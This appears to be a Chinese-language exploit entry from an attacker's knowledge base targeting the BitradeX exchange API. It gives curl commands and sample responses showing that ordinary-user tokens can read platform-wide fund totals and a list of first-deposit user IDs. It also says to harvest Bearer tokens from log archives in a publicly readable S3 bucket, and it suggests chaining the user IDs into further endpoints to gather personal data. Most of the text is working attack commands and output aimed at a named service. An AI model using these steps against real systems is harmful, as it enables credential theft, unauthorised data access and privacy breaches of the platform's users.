# BitradeX /v1/spot/balance/* 普通用户即可读取平台资金总览与首充 UID 清单
# 来源：spot-biz-balance OpenAPI（见 KB bitradex-app-v3-api-docs-normal-user-openapi-leak-internal-a）中
#       /internal/* 之外的同名 public 路径，网关仅校验登录态，不校验角色/内部来源。

## 前置
# - 任一有效普通用户 accessToken（Bearer JWT，accountLevel=1）
#   本靶标可取：匿名可读 S3 桶 static2.bitradex.co 的 app/user/rpt/*.zip 日志包 grep 'Bearer '
# - 移动端 UA；不带 user-id / account-id 头（网关对非空 user-id 返回 499 Illegal request）
# - 只读，请求间隔 >= 2s

HOST=https://www.bitradex.ai
TOKEN='<普通用户JWT>'
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148'

## 1) 平台级资金总览（充值/提现/现货/理财/合约聚合额）
curl -sk --noproxy '*' -A "$UA" -H "Authorization: Bearer $TOKEN" \
  "$HOST/v1/spot/balance/fund/platform/sum"
# 200
# {"code":0,"msg":"success","data":{
#   "platformTotalInvestU":96049784.868445719998114514,
#   "platformTotalSpotU":371602320.283238540003496805,
#   "platformWithdrawSumAmount":353064719.598111544904071500,
#   "platformDepositSumAmount":665295659.479783363880536800,
#   "platformTotalFuturesU":70053111.733491830000000000
# },"ts":1793816620460}

## 2) 首充用户 UID 清单（用户枚举/定向）
curl -sk --noproxy '*' -A "$UA" -H "Authorization: Bearer $TOKEN" \
  "$HOST/v1/spot/balance/fund/first/deposit"
# 200
# {"code":0,"msg":"success","data":{"id":520,
#   "userIds":"76636428914,83956526752,60789718748,77102339245,75006704314,...,765504401..."}}

## 3) 阴性对照：边界为登录态而非匿名
curl -sk --noproxy '*' -A "$UA" \
  "$HOST/v1/spot/balance/fund/platform/sum"
# 401 {"code":401,"msg":"Token expire."}

## 判据
# pass : HTTP 200 + code=0 + data 含上述字段（平台总览 5 个 platform* 键；首充 data.userIds 为逗号分隔 11 位 uid）
# fail : 401=token 无效 / 456|444=UA 非移动端 / 499=带了 user-id 头 / 404=入口或路径不符

## 影响边界
# 仅平台经营数据与 uid 池泄露，不直接转移资金；uid 清单可接 /v1/user/detail|auth、
# /v1/invite/public/invite/getUidsByPid 等做 PII/团队关系扩展（见相关 KB 条目）。
